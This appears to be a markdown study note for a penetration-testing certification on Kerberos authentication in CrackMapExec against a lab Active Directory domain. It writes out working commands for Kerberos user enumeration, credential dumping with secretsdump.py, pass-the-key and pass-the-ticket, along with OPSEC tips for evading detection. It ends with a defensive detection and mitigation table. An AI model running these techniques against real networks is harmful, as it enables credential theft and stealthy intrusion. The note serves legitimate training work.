`
---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - crackmapexec
  - kerberos
date: "2026-09-07"
status: complete
difficulty: intermediate
---

# CrackMapExec: Kerberos Authentication

> **🎯 Objective:** Master Kerberos authentication techniques in CrackMapExec (CME) for SMB, LDAP, and MSSQL protocols to improve stealth and unlock advanced enumeration features.

---

## 📋 Overview

By default, CME uses NTLM authentication. Switching to Kerberos provides significant Operational Security (OPSEC) advantages and enables built-in user enumeration without triggering account lockouts. 

**Key Concepts:**
- FQDN Resolution (Mandatory for Kerberos)
- `--kerberos` flag (Username/Password & Hash)
- AES-128 / AES-256 Key Authentication
- CCache Files (Pass-the-Ticket via `--use-kcache`)
- Built-in Kerbrute (User Enumeration & ASREPRoasting)

---

## 🌐 Phase 1: Prerequisites (DNS Resolution)

Kerberos strictly relies on Fully Qualified Domain Names (FQDNs). If you target an IP address, the Key Distribution Center (KDC) will reject the request. You **must** manually map the target IP to its domain name in your Linux `/etc/hosts` file.

### Configuring `/etc/hosts`
```bash
# Append the target IP and its FQDNs to the hosts file
echo -e "\n10.129.203.121 dc01.inlanefreight.htb dc01 inlanefreight inlanefreight.htb" | sudo tee -a /etc/hosts
```

> [!WARNING] The Golden Rule of Kerberos
> If you skip adding the FQDN to `/etc/hosts`, **all** Kerberos authentication attempts in CME will fail. 

---

## 🔑 Phase 2: Authentication Methods

### Method 1: Username & Password (or Hash)
Force CME to use Kerberos instead of NTLM by appending the `--kerberos` (or `-k`) flag.

```bash
crackmapexec smb 10.129.203.121 -u robert -p 'Inlanefreight01!' --kerberos --shares
```

### Method 2: Built-in User Enumeration (Kerbrute Alternative)
CME can enumerate valid users and identify ASREPRoastable accounts without causing account lockouts. It does this by requesting TGTs without pre-authentication.

```bash
crackmapexec smb 10.129.203.121 -u user_list.txt -p FakePassword123 --kerberos
```

**Interpreting the Output:**
| KDC Response | Meaning |
|---|---|
| `KDC_ERR_C_PRINCIPAL_UNKNOWN` | The username **does not exist** in the domain. |
| `KDC_ERR_PREAUTH_FAILED` | The username **exists**, but requires a valid password (pre-auth failed). |
| `account vulnerable to asreproast attack` | The username exists and **does not require pre-authentication** (ASREPRoastable). |

> [!TIP] OPSEC Note
> This enumeration method will **not** lock out accounts, but it **will** generate Windows Event ID 4768 (A Kerberos authentication ticket was requested) if defenders are monitoring Kerberos logs.

### Method 3: AES-128 / AES-256 Keys
Using AES keys (often dumped via `secretsdump.py`) is the **most stealthy** method. The network traffic perfectly mimics legitimate Kerberos traffic, bypassing many NTLM-specific detection rules.

```bash
# Extract AES keys using Impacket
secretsdump.py INLANEFREIGHT.HTB/julio:Password1@10.129.203.121

# Authenticate using the AES256 key
crackmapexec smb 10.129.203.121 -u julio --aesKey 77da7057b42509a1d086f4f58e7252ad673b1940be2f741c496c577d10e4df76
```

### Method 4: CCache Files (Pass-the-Ticket)
Use a captured or generated Kerberos ticket (`.ccache` file) to authenticate without needing the plaintext password or hash.

```bash
# 1. Generate the ticket using Impacket
getTGT.py inlanefreight.htb/robert:'Inlanefreight01!' -dc-ip 10.129.203.121

# 2. Set the environment variable to point to the ticket
export KRB5CCNAME=$(pwd)/robert.ccache

# 3. Authenticate using the ticket (No username/password needed)
crackmapexec smb 10.129.203.121 --use-kcache
```

> [!WARNING] The MSSQL Protocol Quirk
> When using `--use-kcache` with **MSSQL**, CME does not automatically convert the IP to an FQDN in the background (unlike SMB/LDAP). You **must** specify the FQDN as the target:
> ```bash
> # WORKS for MSSQL:
> crackmapexec mssql dc01.inlanefreight.htb --use-kcache
> 
> # WILL FAIL for MSSQL:
> crackmapexec mssql 10.129.203.121 --use-kcache
> ```

---

## 🗺️ Exam Mental Model

```text
Add FQDN to /etc/hosts -> Choose Auth Method (User/Pass, AES, or CCache) -> Add --kerberos or --use-kcache -> Execute CME Command
```

> [!SUCCESS] Kerberos Rule of Thumb
> Always use Kerberos (`--kerberos` or `--use-kcache`) over NTLM when operating in an Active Directory environment to reduce noise and bypass NTLM-specific monitoring.

---

## 🛡️ Defensive Perspective

| Attack / Technique | Detection | Mitigation |
|---|---|---|
| **User Enumeration (Kerbrute)** | Monitor for high volumes of Event ID 4768 with `KDC_ERR_PREAUTH_FAILED` or `C_PRINCIPAL_UNKNOWN`. | Implement account lockout policies (though Kerbrute avoids this), monitor for anomalous TGT request rates. |
| **ASREPRoasting** | Monitor Event ID 4768 for accounts where `Pre-Authentication` is disabled. | Enforce Kerberos Pre-Authentication for all user accounts (default in modern AD). |
| **Pass-the-Ticket (CCache)** | Monitor for abnormal ticket usage, tickets originating from unexpected IP addresses, or golden/silver ticket anomalies. | Limit ticket lifetimes, implement Privileged Access Workstations (PAWs), use Protected Users group. |
| **AES Key Auth** | Difficult to detect as it mimics normal traffic. Look for anomalous service ticket requests. | Regularly rotate `krbtgt` and machine account passwords (resets AES keys). |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **FQDN is Mandatory:** Kerberos will fail if the target IP is not mapped to its FQDN in `/etc/hosts`.
> 2. **The Flags:** Use `--kerberos` for username/password/hash, and `--use-kcache` for CCache files.
> 3. **Safe Enumeration:** CME can safely enumerate users and find ASREPRoastable accounts via Kerberos without triggering account lockouts.
> 4. **Maximum Stealth:** Use `--aesKey` for the highest level of OPSEC, as the traffic perfectly mimics legitimate domain authentication.
> 5. **MSSQL Quirk:** Always use the FQDN (not IP) when using `--use-kcache` with the MSSQL protocol.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Kerberoasting and ASREPRoasting]]
- [[Pass the Ticket (PtT)]]
- [[Impacket Toolkit]]

---

## 🧪 Practice

- [ ] Add a target Domain Controller's IP and FQDN to your `/etc/hosts` file.
- [ ] Run a CME SMB scan using `--kerberos` and a valid username/password.
- [ ] Use CME with `--kerberos` and a list of fake users to observe the `KDC_ERR_C_PRINCIPAL_UNKNOWN` vs `KDC_ERR_PREAUTH_FAILED` outputs.
- [ ] Generate a `.ccache` file using `getTGT.py`, export `KRB5CCNAME`, and authenticate using `--use-kcache`.
- [ ] Attempt to use `--use-kcache` with MSSQL using an IP address, observe the failure, and then retry using the FQDN.
```